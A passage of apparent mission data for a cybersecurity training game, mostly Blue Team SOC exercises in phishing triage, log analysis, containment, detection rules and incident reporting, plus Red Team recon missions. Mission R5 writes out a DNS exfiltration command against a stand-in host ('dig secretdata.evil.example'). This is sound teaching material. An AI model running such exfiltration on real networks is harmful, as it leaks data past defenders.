 "id": "B1", "side": "BLUE TEAM — NIGHT SHIFT", "title": "The Phish Lands",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B1 — THE PHISH LANDS  (Blue Team)
First night on solo SOC shift. 23:58. A user reports a weird email.

Your inbox is in inbox/ — ls it, cat the suspicious one.
Check it like an analyst: sender domain, headers, the link.
Investigate the link domain with dig / whois / curl -I — do NOT open it
in a browser. Then quarantine it:
  mv inbox/urgent-invoice.eml quarantine/
""",
 "objectives": [
   ("read", "Read the suspicious email: cat inbox/urgent-invoice.eml", lambda sh: _output_has(sh, ["urgent-invoice.eml"], "halcyon-support.net")),
   ("domain", "Investigate the link domain: dig or whois halcyon-support.net", lambda sh: _output_has(sh, ["dig", "halcyon-support.net"], "185.220.101.47") or _output_has(sh, ["whois", "halcyon-support.net"], "2026-11-13")),
   ("curl", "Peek at the link safely: curl -I http://halcyon-support.net/...", lambda sh: _output_has(sh, ["curl", "halcyon-support.net"], "fake login")),
   ("quar", "Quarantine it: mv inbox/urgent-invoice.eml quarantine/", lambda sh: "quarantined" in sh.flags),
 ],
 "hints": [
   "ls inbox/  then  cat inbox/urgent-invoice.eml — read the From: line and the Received: line.",
   "The link is halcyon-support.net — NOT halcyon.shop. Try: dig halcyon-support.net  and  whois halcyon-support.net",
   "curl -I http://halcyon-support.net/invoice/4471  shows it's a fake login page. Then: mv inbox/urgent-invoice.eml quarantine/",
 ],
 "quiz": [
   ("The sender domain is halcyon-support.net. The real one is?", ["halcyon.shop"], "Look-alike domains are the #1 phishing tell. Always compare character by character."),
   ("When was halcyon-support.net registered?", ["yesterday", "nov 13", "13"], "Yesterday (Nov 13). Brand-new domain + urgent invoice = phish."),
 ],
 "debrief": """DEBRIEF — B1
You triaged like a real analyst: read the email, checked headers,
investigated the domain (new, privacy-protected, shady IP), peeked with
curl -I instead of clicking, and quarantined it.
But Sarah already clicked it last night — that's B2. The phish was the
door. The logs will show who walked through it.
+100 pts.""",
},
{
 "id": "B2", "side": "BLUE TEAM — NIGHT SHIFT", "title": "Log Hunt",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B2 — LOG HUNT  (Blue Team)
Sarah clicked the phish. Now find what the attacker did.
The evidence is in /var/log/auth.log — 70+ lines. Don't read it all.
Use the pipeline: grep -> awk -> sort -> uniq -c

Try:  grep Failed /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -nr
Then: grep Accepted /var/log/auth.log
Then: ps aux  and  ss -tuna — what's running, and who is it talking to?
""",
 "objectives": [
   ("grep", "Find the failures: grep Failed /var/log/auth.log", lambda sh: _output_has(sh, ["grep", "failed", "auth.log"], "Failed password") or _output_has(sh, ["grep", "failed", "auth.log"], "185.220.101.47")),
   ("count", "Count attackers: ... | sort | uniq -c ...", lambda sh: _pipeline_has(sh, "grep", "awk", "sort", "uniq -c") and _output_has(sh, ["uniq -c"], "185.220.101.47")),
   ("accepted", "Find the successful login: grep Accepted /var/log/auth.log", lambda sh: _output_has(sh, ["grep", "accepted", "auth.log"], "185.220.101.47")),
   ("ps", "List processes: ps aux — find the weird one", lambda sh: _output_has(sh, ["ps"], ".miner")),
   ("ss", "Check connections: ss -tuna — find the callback", lambda sh: _output_has(sh, ["ss"], "185.220.101.47")),
 ],
 "hints": [
   "grep Failed /var/log/auth.log — then pipe it: | awk '{print $11}' | sort | uniq -c | sort -nr  ($11 is the IP field)",
   "One IP has 47 failures then a success: grep Accepted /var/log/auth.log — what IP?",
   "ps aux — look for PID 1337, high CPU, running from /tmp. ss -tuna — look for ESTAB to 185.220.101.47:4444",
 ],
 "quiz": [
   ("Which IP attacked Sarah's account?", ["185.220.101.47"], "185.220.101.47 — 47 failed logins, then one success. That's the IOC. Write it down."),
   ("Which PID is the miner, and where is it running from?", ["1337", "/tmp"], "PID 1337, /tmp/.miner, 89% CPU. Legit software doesn't run from /tmp like that.", "all"),
 ],
 "debrief": """DEBRIEF — B2
That pipeline is the single most useful SOC skill there is:
grep to filter, awk to pick a field, sort | uniq -c to count,
sort -nr to rank the worst first. You used it to turn 70 lines of
noise into one attacker IP, one compromised account, one miner,
and one callback to 185.220.101.47:4444.
IOC list so far: IP 185.220.101.47, user sarah, PID 1337, /tmp/.miner
+150 pts.""",
},
{
 "id": "B3", "side": "BLUE TEAM — NIGHT SHIFT", "title": "Contain & Report",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B3 — CONTAIN & REPORT  (Blue Team)
You found them. Now stop them — in this order:
  1. Block the IP:   iptables -A INPUT -s 185.220.101.47 -j DROP
  2. Kill the miner: kill 1337
  3. Lock the account: passwd -l sarah
Then write the incident report — the game will ask you 3 questions.
Containment first, report second. That's incident response.
""",
 "objectives": [
   ("block", "Block the attacker IP with iptables", lambda sh: "blocked_ip" in sh.flags),
   ("kill", "Kill the miner: kill 1337", lambda sh: "killed_miner" in sh.flags),
   ("lock", "Lock Sarah's account: passwd -l sarah", lambda sh: "account_locked" in sh.flags),
 ],
 "hints": [
   "iptables -A INPUT -s 185.220.101.47 -j DROP",
   "kill 1337  (check ps aux if you forgot the PID)",
   "passwd -l sarah  — then the report questions will appear.",
 ],
 "quiz": [],
 "debrief": """DEBRIEF — B3
Contained: IP blocked, miner killed, account locked.
You played both sides of the same night — you know exactly how
Ghost got in, because you were Ghost. That's the point: Red teaches
you what to look for, Blue teaches you what to do about it.
Next skills to learn (v0.2): malware hashes with sha256sum,
DNS tunnelling, lateral movement, and writing detection rules.
+150 pts. Blue Team campaign complete.""",
},

{
 "id": "B14", "side": "BLUE TEAM — NIGHT SHIFT", "title": "The Incident Report",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B14 — THE INCIDENT REPORT  (Blue Team)
You contained the attack. Now prove you understood it — from
YOUR campaign's evidence, not from memory.

The timeline command shows the campaign's events out of order:
  timeline
Put them in attack order:
  timeline order <n> <n> <n> <n> <n> <n> <n>

Then name every indicator from the evidence:
  indicators <attacker-IP> <phish-domain> <user> <miner-PID> <callback-port>

Then write the report:
  report
It saves to incident-report.txt and is graded: it must name the
real IP, domain, user, PID and port, and cover the attack from
recon to containment. A wrong IP or a skipped step sends it back,
like a real one would.
""",
 "objectives": [
   ("timeline-order", "Reconstruct the timeline: timeline, then timeline order ...", lambda sh: "timeline_ordered" in sh.flags),
   ("indicators", "Name all five indicators: indicators <ip> <domain> <user> <pid> <port>", lambda sh: "indicators_named" in sh.flags),
   ("report", "Write the incident report: report", lambda sh: "report_written" in sh.flags),
 ],
 "hints": [
   "timeline — the events are shuffled. Think: what had to happen FIRST for the next step to work?",
   "indicators <ip> <domain> <user> <pid> <port> — find each one in the logs (auth.log, ps, ss), not from memory.",
   "report — it must name the real IP, domain, user, PID and port, and mention recon first and containment last.",
 ],
 "quiz": [
   ("What does a good incident report prove — that you contained it, or that you can show HOW it happened, step by step?", ["how", "how it happened", "step by step"], "How it happened, step by step — timeline, indicators, impact, fix. 'We blocked it' is not a report."),
   ("Why must the report name the REAL indicators, not last week's?", ["different", "changed", "new", "this attack"], "Because this attack's IP, PID and port are different. A report with last week's IOCs sends the next defender hunting a ghost."),
 ],
 "debrief": """DEBRIEF — B14
You closed the loop: Red left traces, Blue found them, and now
there is a written record — timeline, indicators, impact, fix —
that any other analyst could pick up and act on. That is the
whole job, end to end.
+200 pts. v0.4 campaign complete — Red and Blue are one attack now.""",
},

{
 "id": "B4", "side": "BLUE TEAM — NIGHT SHIFT", "title": "The Queue",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B4 — THE QUEUE  (Blue Team)
Week 2. Five alerts are waiting. Nobody tells you which are real.
Open the queue: alerts
Investigate one: investigate AL-101
Then decide: triage AL-101 true-positive | false-positive
Real ones: escalate them. Noise: close them.
Triage the CRITICAL one first — order matters, and closing a real
attack as a false positive is the worst mistake you can make.
""",
 "objectives": [
   ("queue", "Open the queue: alerts", lambda sh: _line_has(sh, "alerts")),
   ("investigate", "Investigate an alert: investigate AL-101", lambda sh: _output_has(sh, ["investigate", "AL-101"], "AL-101")),
   ("critical-first", "Triage the CRITICAL alert first", lambda sh: len(sh.triage_order) > 0 and sh.triage_order[0] in ("AL-101", "AL-102")),
   ("triage-real", "Correctly triage the real attacks (AL-101 and AL-102)", lambda sh: "triaged_AL-101" in sh.flags and "triaged_AL-102" in sh.flags),
   ("triage-noise", "Correctly triage the noise (AL-103, AL-104, AL-105)", lambda sh: "triaged_AL-103" in sh.flags and "triaged_AL-104" in sh.flags and "triaged_AL-105" in sh.flags),
   ("escalate", "Escalate a real attack: escalate AL-101", lambda sh: "escalated_AL-101" in sh.flags),
   ("close", "Close a false positive: close AL-103", lambda sh: "closed_AL-103" in sh.flags),
 ],
 "hints": ["alerts — then investigate AL-101. Read its evidence before you decide anything.", "CRITICAL first: triage AL-101, then AL-102. The others can wait.", "A login from a new city is not automatically an attack — check WHO it is and whether they travel."],
 "quiz": [
   ("Severity is based on what two things? (two words, e.g. 'impact likelihood')", ["impact likelihood", "likelihood impact", "impact and likelihood"], "Severity = impact x likelihood. A scary-looking alert on a test box is LOW; a quiet alert on the payment server is CRITICAL."),
   ("What is a false positive, in one phrase?", ["legit activity", "legitimate activity", "real activity", "normal activity"], "A false positive is an alert on legitimate activity — not a broken rule, just an alert without context."),
 ],
 "debrief": """DEBRIEF — B4
You worked a real queue: 2 real attacks, 3 false positives.
The skill is not spotting the scary one — it is not escalating the
noise, and not closing the real one. Every false positive you close
correctly saves the IR team an hour; every real one you close costs
the company a breach.
+150 pts.""",
},
{
 "id": "B5", "side": "BLUE TEAM — NIGHT SHIFT", "title": "Detection Rules",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B5 — DETECTION RULES  (Blue Team)
You caught the Halcyon attacker once. Now write the rules that
would catch the NEXT one.
Build two rules:  rule new ioc-rule   and   rule new behaviour-rule
Then test them both against a FRESH log (/var/log/test-auth.log)
with a DIFFERENT attacker and a DIFFERENT IP:
  rule test ioc-rule
  rule test behaviour-rule
Watch which one still fires — and why.
""",
 "objectives": [
   ("rule-ioc", "Create the IOC rule: rule new ioc-rule", lambda sh: "rule_ioc-rule" in sh.flags),
   ("rule-beh", "Create the behavioural rule: rule new behaviour-rule", lambda sh: "rule_behaviour-rule" in sh.flags),
   ("test-ioc", "Test the IOC rule on the fresh log: rule test ioc-rule", lambda sh: "rule_ioc_tested" in sh.flags),
   ("test-beh", "Test the behavioural rule: rule test behaviour-rule", lambda sh: "rule_behaviour_tested" in sh.flags),
   ("read-log", "Read the fresh log yourself: cat /var/log/test-auth.log", lambda sh: _output_has(sh, ["test-auth.log"], "Failed password")),
 ],
 "hints": ["rule new ioc-rule — then rule new behaviour-rule. One catches an IP, one catches a pattern.", "rule test ioc-rule — look at the Hits number. Then rule test behaviour-rule.", "cat /var/log/test-auth.log — the new attacker is in there, with a new IP. Your IOC rule knows the OLD one."],
 "quiz": [
   ("Why is an IOC rule brittle? (one word: what does the attacker do?)", ["change", "changes", "rotate", "rotates"], "The attacker changes the IP / domain / hash, and the IOC is dead. IOCs are a snapshot, not a defence."),
   ("What does a behavioural rule catch that an IOC cannot?", ["behaviour", "behavior", "pattern", "technique"], "Behaviour — what the attacker DOES. Many failures then a success looks the same no matter what IP it comes from."),
 ],
 "debrief": """DEBRIEF — B5
The IOC rule got 0 hits on the fresh log. The behavioural rule fired.
That is the whole lesson: IOCs are for hunting a known attacker,
behaviour is for catching the next one. A good SOC writes both —
IOCs for speed, behaviour for coverage — and tunes both so they
do not drown you in false positives.
+150 pts.""",
},
{
 "id": "B6", "side": "BLUE TEAM — NIGHT SHIFT", "title": "MITRE ATT&CK",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B6 — MITRE ATT&CK  (Blue Team)
Take the whole Halcyon night and map it to MITRE ATT&CK, the
shared language every SOC uses.
List the tactics: mitre
Map an event: map phishing T1566.001
Events to map: recon, phishing, valid-accounts, privesc, miner, callback
(and web-exploit if you remember R1's old Apache)
Then build the timeline: timeline
""",
 "objectives": [
   ("map-phish", "Map the phish: map phishing T1566.001", lambda sh: "mapped_phishing" in sh.flags),
   ("map-valid", "Map the stolen login: map valid-accounts T1078", lambda sh: "mapped_valid-accounts" in sh.flags),
   ("map-privesc", "Map the escalation: map privesc T1068", lambda sh: "mapped_privesc" in sh.flags),
   ("map-callback", "Map the callback: map callback T1071", lambda sh: "mapped_callback" in sh.flags),
   ("timeline", "Build the attack timeline: timeline", lambda sh: "timeline_built" in sh.flags),
 ],
 "hints": ["mitre — read the technique list, then map phishing T1566.001", "The stolen password is not phishing — it is Valid Accounts. Try map valid-accounts T1078", "The SUID escalation is T1068, the callback is T1071. Then: timeline"],
 "quiz": [
   ("Which technique is spearphishing? (the T-number)", ["T1566.001", "t1566.001"], "T1566.001 — Spearphishing Link. The .001 means 'link' (vs attachment)."),
   ("Which technique is a stolen / valid account login?", ["T1078", "t1078"], "T1078 — Valid Accounts. A real password used by the wrong person."),
 ],
 "debrief": """DEBRIEF — B6
You just wrote an incident report any SOC in the world can read:
T1595 recon, T1566.001 phishing, T1078 valid accounts, T1068 privesc,
T1496 miner, T1071 callback. Same attack, same words, everywhere.
That shared language is why ATT&CK matters — it turns a story
into a checklist other defenders can actually use.
+150 pts.""",
},
{
 "id": "B7", "side": "BLUE TEAM — NIGHT SHIFT", "title": "The Adaptive Attacker",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B7 — THE ADAPTIVE ATTACKER  (Blue Team, CAPSTONE)
Tonight the attacker is DIFFERENT. The game picked one of three
attacks at random when this mission started — you do NOT know which.
The old answers (185.220.101.47, sarah, PID 1337) are WRONG here.
If you just repeat B2, you will fail.
Work it blind: alerts, then investigate the logs FRESH.
Find the NEW attacker IP, the NEW entry point, and the NEW process.
Then contain it: block the IP, stop the process, lock the account
(or remove the webshell, if that is what you find).
""",
 "objectives": [
   ("triage", "Triage the real alert correctly", lambda sh: "triaged_AL-201" in sh.flags),
   ("find-ip", "Find the NEW attacker IP in the logs", lambda sh: sh.variant_ip is not None and _output_has(sh, ["grep"], sh.variant_ip)),
   ("find-entry", "Find how they got in (user, webshell, or domain)", lambda sh: (sh.variant_user is not None and _output_has(sh, ["grep"], sh.variant_user)) or _output_has(sh, ["cat"], "shell.php") or _output_has(sh, ["grep"], "shell.php")),
   ("contain", "Block the NEW attacker IP: iptables -A INPUT -s <IP> -j DROP", lambda sh: sh.variant_ip is not None and sh.variant_ip in sh.blocked_ips),
   ("stop", "Stop it: kill the process, lock the account, or remove the webshell", lambda sh: (sh.variant_pid is not None and sh.variant_pid in sh.killed) or (sh.variant_user is not None and sh.variant_user in sh.locked_users) or "webshell_removed" in sh.flags),
 ],
 "hints": ["alerts — investigate the real one, but do NOT trust the old IOCs. The IP, user and process are all different tonight.", "grep the logs FRESH: grep Failed /var/log/auth.log — or, if there are no failures, check the web log instead.", "Contain what YOU found, not what B2 found: block YOUR ip, kill YOUR pid."],
 "quiz": [
   ("Why can you not just memorise the last incident's IOCs?", ["change", "changes", "different", "attacker changes"], "The attacker changes IP, domain, user and technique. IOCs are history; behaviour and fresh evidence are the job."),
   ("What should you investigate first in a new incident?", ["evidence", "logs", "alerts", "the evidence"], "The evidence in front of you — the logs and alerts from THIS incident, not the last one."),
 ],
 "debrief": """DEBRIEF — B7
You did not repeat B2 — you investigated a new attack from scratch
and contained it. That is the job. IOCs change, techniques change,
attackers change. The method does not: triage, investigate the
evidence, contain what you actually found, report it clearly.
+200 pts. v0.2 campaign complete — you are thinking like an analyst now.""",
},

{
 "id": "R4", "side": "RED TEAM — GHOST", "title": "IPv6 Recon",
 "user": "ghost", "host": "kali", "cwd": "/home/ghost",
 "brief": """MISSION R4 — IPv6 RECON  (Red Team)
Halcyon patched the IPv4 holes. But did anyone check IPv6?
Recon the IPv6 side: dig AAAA halcyon.shop, nmap -6 halcyon.shop.
Find the host everyone forgot.
""",
 "objectives": [
   ("dig6", "Look up the IPv6 record: dig AAAA halcyon.shop", lambda sh: _output_has(sh, ["dig", "AAAA"], "2001:db8::5")),
   ("nmap6", "Scan over IPv6: nmap -6 halcyon.shop", lambda sh: "nmap6_halcyon.shop" in sh.flags),
   ("ping6", "Confirm it answers: ping6 2001:db8::5", lambda sh: _line_has(sh, "ping6", "2001:db8::5")),
 ],
 "hints": ["dig AAAA halcyon.shop — AAAA is IPv6.", "nmap -6 halcyon.shop — same scan, different stack.", "ping6 2001:db8::5 — if it answers, it is reachable over IPv6."],
 "quiz": [
   ("Why do attackers scan IPv6 separately?", ["forgotten", "missed", "different"], "Because defenders often forget it. An IPv6-only host is a whole attack surface nobody is watching."),
 ],
 "debrief": """DEBRIEF — R4
Same host, second network. Your IPv4 scan in R1 missed this
entire surface — and so would a defender who only watches IPv4.
+100 pts.""",
},
{
 "id": "R5", "side": "RED TEAM — GHOST", "title": "DNS Exfiltration",
 "user": "ghost", "host": "kali", "cwd": "/home/ghost",
 "brief": """MISSION R5 — DNS EXFILTRATION  (Red Team)
You are inside. Now get data OUT — without tripping the firewall.
DNS is almost never blocked. Hide data in subdomains:
  dig <data>.evil.example
Try it, then check the DNS log to see your queries land.
""",
 "objectives": [
   ("read-notes", "Read the exfil notes: cat /home/ghost/osint/dns-exfil.txt", lambda sh: _output_has(sh, ["dns-exfil.txt"], "evil.example")),
   ("exfil", "Exfiltrate via DNS: dig secretdata.evil.example", lambda sh: _line_has(sh, "dig", "evil.example")),
   ("check-log", "Confirm it landed: grep evil.example /var/log/dns.log", lambda sh: _output_has(sh, ["grep", "evil.example"], "evil.example")),
 ],
 "hints": ["cat /home/ghost/osint/dns-exfil.txt — how does the tunnel work?", "dig secretdata.evil.example — the data IS the subdomain.", "grep evil.example /var/log/dns.log — your queries are in there. So is the defender's evidence."],
 "quiz": [
   ("Why is DNS a good exfiltration channel for an attacker?", ["never blocked", "allowed", "not blocked"], "DNS is allowed everywhere — blocking it breaks the network. So data hidden in DNS queries slips out in plain sight."),
 ],
 "debrief": """DEBRIEF — R5
You just did B9 from the other side. Same tunnel, same logs —
now you know exactly what the defender sees, and why volume
and randomness are what give it away.
+100 pts.""",
},
{
 "id": "B8", "side": "BLUE TEAM — NIGHT SHIFT", "title": "IPv6: The Invisible Network",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B8 — IPv6: THE INVISIBLE NETWORK  (Blue Team)
The attacker is back — but there is NO IPv4 address in the logs.
Your old IOC rule watched IPv4 only, and saw nothing.
Learn IPv6 fast: ip -6 addr, ss -6, dig AAAA, ping6.
Find the attacker at their IPv6 address, block them with ip6tables,
and fix the rule so it watches IPv6 too.
""",
 "objectives": [
   ("ip6-addr", "List IPv6 addresses: ip -6 addr", lambda sh: _output_has(sh, ["ip", "-6", "addr"], "2001:db8::5")),
   ("dig-aaaa", "Look up the IPv6 DNS record: dig AAAA halcyon.shop", lambda sh: _output_has(sh, ["dig", "AAAA"], "2001:db8::5")),
   ("find-ip6", "Find the attacker IPv6 in the logs: grep 2001:db8 /var/log/auth.log", lambda sh: _output_has(sh, ["grep"], "2001:db8:85a3::8a2e:370:7334")),
   ("ss6", "Check IPv6 connections: ss -6", lambda sh: _output_has(sh, ["ss", "-6"], "2001:db8:85a3")),
   ("block-ip6", "Block the attacker IPv6: ip6tables -A INPUT -s 2001:db8:85a3::8a2e:370:7334 -j DROP", lambda sh: "2001:db8:85a3::8a2e:370:7334" in sh.blocked_ips),
 ],
 "hints": ["ip -6 addr — this host is dual-stack. IPv4 is not the whole network.", "dig AAAA halcyon.shop — AAAA is the IPv6 DNS record (A is IPv4).", "grep 2001:db8 /var/log/auth.log — then ss -6, then block it with ip6tables."],
 "quiz": [
   ("What does AAAA mean in DNS? (two words)", ["ipv6 address", "ipv6 record"], "AAAA is the IPv6 address record. A = IPv4, AAAA = IPv6 (four As, 128 bits)."),
   ("Why did the IPv4-only rule miss this attacker?", ["ipv6", "no ipv4", "different"], "The attacker used IPv6 only. A rule that only watches IPv4 is blind to half the network."),
 ],
 "debrief": """DEBRIEF — B8
You just defended the half of the network most SOCs forget.
IPv6 is not the future — it is already on, dual-stack, on almost
every host you will ever defend. If your rules, logs and blocks
only cover IPv4, IPv6 is a free tunnel in.
+150 pts.""",
},
{
 "id": "B9", "side": "BLUE TEAM — NIGHT SHIFT", "title": "DNS Tunnelling",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B9 — DNS TUNNELLING  (Blue Team)
Data is leaving, but not by download. Thousands of DNS lookups
to weird subdomains: a1b2c3d4.evil.example, x9y8z7.evil.example.
Data hidden in subdomains, one query at a time.
Find the parent domain, count the queries, dig it, find the
process doing the lookups, kill it, block its IP.
""",
 "objectives": [
   ("grep-dns", "Find the weird domain: grep evil.example /var/log/dns.log", lambda sh: _output_has(sh, ["grep", "evil.example"], "evil.example")),
   ("count-dns", "Count queries per domain: grep evil.example /var/log/dns.log | sort | uniq -c", lambda sh: _pipeline_has(sh, "grep", "evil.example") and _output_has(sh, ["uniq -c"], "evil.example")),
   ("dig-dns", "Look up the parent domain: dig evil.example", lambda sh: _output_has(sh, ["dig", "evil.example"], "198.51.100.23") or _line_has(sh, "dig", "evil.example")),
   ("find-proc", "Find the tunnelling process: ps aux", lambda sh: _output_has(sh, ["ps"], "dnscat")),
   ("stop-dns", "Kill it and block its IP: kill 3041, iptables -A INPUT -s 198.51.100.23 -j DROP", lambda sh: 3041 in sh.killed and "198.51.100.23" in sh.blocked_ips),
 ],
 "hints": ["grep evil.example /var/log/dns.log — how many queries are there? Count them with sort | uniq -c.", "dig evil.example — what IP does the parent domain point to?", "ps aux — look for dnscat. Kill it (3041), then block 198.51.100.23."],
 "quiz": [
   ("Why do attackers love DNS for exfiltration?", ["never blocked", "not blocked", "allowed", "dns is allowed"], "DNS is almost never blocked — every host needs it. So attackers hide data in it, in plain sight."),
   ("What gave the tunnel away — one bad domain, or volume + randomness?", ["volume", "randomness", "volume and randomness"], "Volume + randomness: thousands of long random subdomains under one parent. One lookup means nothing; the pattern is the tell."),
 ],
 "debrief": """DEBRIEF — B9
You caught exfiltration with no malware alert at all — just DNS
logs and counting. The tell was behavioural: volume, randomness,
one parent domain doing all the talking. Block the domain, kill
the process, and the tunnel collapses.
+150 pts.""",
},
{
 "id": "B10", "side": "BLUE TEAM — NIGHT SHIFT", "title": "Malware: Hash It",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B10 — MALWARE: HASH IT  (Blue Team)
A suspicious file landed in /tmp: invoice.pdf.exe
Do NOT run it. Investigate it: sha256sum it, compare the hash
to threat intel, strings it, file it — then quarantine it.
Careful: a second file has a similar name. Hash, don't guess.
""",
 "objectives": [
   ("hash", "Fingerprint it: sha256sum /tmp/invoice.pdf.exe", lambda sh: _line_has(sh, "sha256sum", "invoice.pdf.exe")),
   ("intel", "Compare to intel: grep the hash in /home/analyst/intel/hashes.txt (or cat the file)", lambda sh: _output_has(sh, ["hashes.txt"], "MALWARE") or _line_has(sh, "cat", "hashes.txt")),
   ("strings", "See what it does: strings /tmp/invoice.pdf.exe", lambda sh: _output_has(sh, ["strings", "invoice.pdf.exe"], "185.220.101.47") or _output_has(sh, ["strings", "invoice.pdf.exe"], "evil")),
   ("filetype", "Check what it really is: file /tmp/invoice.pdf.exe", lambda sh: _output_has(sh, ["file", "invoice.pdf.exe"], "executable")),
   ("quarantine", "Quarantine it: mv /tmp/invoice.pdf.exe quarantine/  (and do NOT quarantine the legit PDF)", lambda sh: "quarantined" in sh.flags and not sh.fs.is_file("/home/analyst/quarantine/report.pdf")),
 ],
 "hints": ["sha256sum /tmp/invoice.pdf.exe — that hash is the file's fingerprint. Compare it to intel/hashes.txt.", "strings /tmp/invoice.pdf.exe — what does it talk to? file /tmp/invoice.pdf.exe — is it really a PDF?", "mv /tmp/invoice.pdf.exe quarantine/ — quarantine the BAD one only. The legit report.pdf stays."],
 "quiz": [
   ("Why is a hash better than a filename for identifying malware?", ["changes", "filename changes", "hash is unique", "unique"], "Filenames change in seconds; the hash is the file's content. Same content, same hash — rename it all you like."),
   ("Why must you never run a suspicious file to 'see what it does'?", ["it runs", "malware runs", "infect", "dangerous"], "Running it IS the infection. Investigate with sha256sum, strings and file — tools that read it without executing it."),
 ],
 "debrief": """DEBRIEF — B10
You handled malware the safe way: fingerprint, compare, inspect,
quarantine — never execute. And you did not quarantine the legit
file just because its name looked similar. Hashes decide, names do not.
+150 pts.""",
},
{
 "id": "B11", "side": "BLUE TEAM — NIGHT SHIFT", "title": "Lateral Movement",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B11 — LATERAL MOVEMENT  (Blue Team)
Sarah logged in from London at 09:00 — and from Singapore at 09:05.
One of those is not her.
Correlate the logs, follow the hop (workstation -> server ->
finance DB), lock the account and block the Singapore IP.
""",
 "objectives": [
   ("find-travel", "Find both logins: grep sarah /var/log/auth.log", lambda sh: _output_has(sh, ["grep", "sarah"], "203.0.113.99")),
   ("find-hop", "Find the hop to the finance DB: grep 10.0.0.23 /var/log/db.log", lambda sh: _output_has(sh, ["grep"], "finance") or _output_has(sh, ["grep", "db.log"], "10.0.0.23")),
   ("lock-acct", "Lock the account: passwd -l sarah", lambda sh: "sarah" in sh.locked_users),
   ("block-sg", "Block the Singapore IP: iptables -A INPUT -s 203.0.113.99 -j DROP", lambda sh: "203.0.113.99" in sh.blocked_ips),
   ("ps-check", "Check what is running on the DB host: ps aux", lambda sh: _output_has(sh, ["ps"], "beacon") or _line_has(sh, "ps")),
 ],
 "hints": ["grep sarah /var/log/auth.log — two cities, five minutes apart. Which one is impossible?", "grep 10.0.0.23 /var/log/db.log — the workstation hopped to the finance DB. That is lateral movement.", "passwd -l sarah, then block 203.0.113.99. Lock the account everywhere, not just one host."],
 "quiz": [
   ("What is impossible travel?", ["two places", "two locations", "same time", "two cities"], "One account in two far-apart places at (almost) the same time. A person cannot be in London and Singapore five minutes apart."),
   ("What is lateral movement?", ["hop", "move", "spread", "hopping"], "Moving from one compromised machine to another inside the network — workstation to server to database — to reach the real target."),
 ],
 "debrief": """DEBRIEF — B11
One stolen account became three compromised machines in minutes.
That is lateral movement: the attacker does not stop at the first
login, they hop. Correlating logs across hosts is how you see the
hop — one log alone just shows a login.
+150 pts.""",
},
{
 "id": "B12", "side": "BLUE TEAM — NIGHT SHIFT", "title": "Ransomware",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B12 — RANSOMWARE  (Blue Team)
Files are being encrypted, fast. .locked everywhere, a ransom
note in /home/sarah/README.txt.
CONTAIN FIRST, investigate second. Kill the encryptor, isolate
the host, then check the backup — a backup you never tested
is not a backup.
""",
 "objectives": [
   ("find-locked", "Find the encrypted files: find /home/sarah -name '*.locked'", lambda sh: _output_has(sh, ["find"], ".locked")),
   ("read-note", "Read the ransom note: cat /home/sarah/README.txt", lambda sh: _output_has(sh, ["README.txt"], "bitcoin") or _output_has(sh, ["README.txt"], "encrypted")),
   ("kill-enc", "Kill the encryptor: kill 5041", lambda sh: 5041 in sh.killed),
   ("isolate", "Isolate the host: iptables -A INPUT -s 198.51.100.44 -j DROP", lambda sh: "198.51.100.44" in sh.blocked_ips),
   ("backup", "Verify the backup: sha256sum /backup/invoices-2026-11-14.tar.gz", lambda sh: _line_has(sh, "sha256sum", "invoices-2026-11-14.tar.gz")),
 ],
 "hints": ["find /home/sarah -name '*.locked' — how far has it spread? Then cat the ransom note.", "ps aux — the encryptor is PID 5041. Kill it FIRST, read the note second. Containment beats investigation here.", "Block 198.51.100.44, then sha256sum the backup — check its hash matches intel before you trust it."],
 "quiz": [
   ("In ransomware, what comes first — containment or investigation?", ["containment", "contain"], "Containment. Every minute you spend reading the note, more files encrypt. Isolate, kill, then investigate."),
   ("Why must you check a backup's hash before restoring it?", ["infected", "compromised", "encrypted", "bad backup"], "Backups can be infected or encrypted too. A hash check proves this copy is the clean one you think it is."),
 ],
 "debrief": """DEBRIEF — B12
You won the race: encryptor killed, host isolated, backup verified
before you trusted it. Ransomware is the one incident where speed
matters more than completeness in the first ten minutes — and where
tested backups are the difference between a bad day and a disaster.
+200 pts.""",
},
{
 "id": "B13", "side": "BLUE TEAM — NIGHT SHIFT", "title": "Threat Hunt",
 "user": "analyst", "host": "soc", "cwd": "/home/analyst",
 "brief": """MISSION B13 — THREAT HUNT  (Blue Team, CAPSTONE)
No alert fired. No queue entry. Just a hypothesis:
someone is already inside and we missed them.
Pick a hypothesis: hunt <your idea>
Then prove it or rule it out with the logs. The game hid one
earlier technique in the noise, at random — a quiet beacon,
a slow exfiltration, or a second account. Find it, contain it,
and report what you found.
""",
 "objectives": [
   ("hypothesis", "State a hypothesis: hunt <your idea>", lambda sh: "hunt_started" in sh.flags),
   ("find-hidden", "Find the hidden IOC in the logs", lambda sh: sh.variant_ip is not None and (_output_has(sh, ["grep"], sh.variant_ip) or _output_has(sh, ["grep"], sh.variant_domain or "___none___"))),
   ("find-foothold", "Find the foothold (process, file, or account)", lambda sh: (sh.variant_pid is not None and _output_has(sh, ["ps"], str(sh.variant_pid))) or _output_has(sh, ["cat"], "backup") or _output_has(sh, ["grep"], "backup")),
   ("contain-hunt", "Contain what you found: block the IP, kill the process, or lock the account", lambda sh: (sh.variant_ip is not None and sh.variant_ip in sh.blocked_ips) or (sh.variant_pid is not None and sh.variant_pid in sh.killed) or (sh.variant_user is not None and sh.variant_user in sh.locked_users)),
 ],
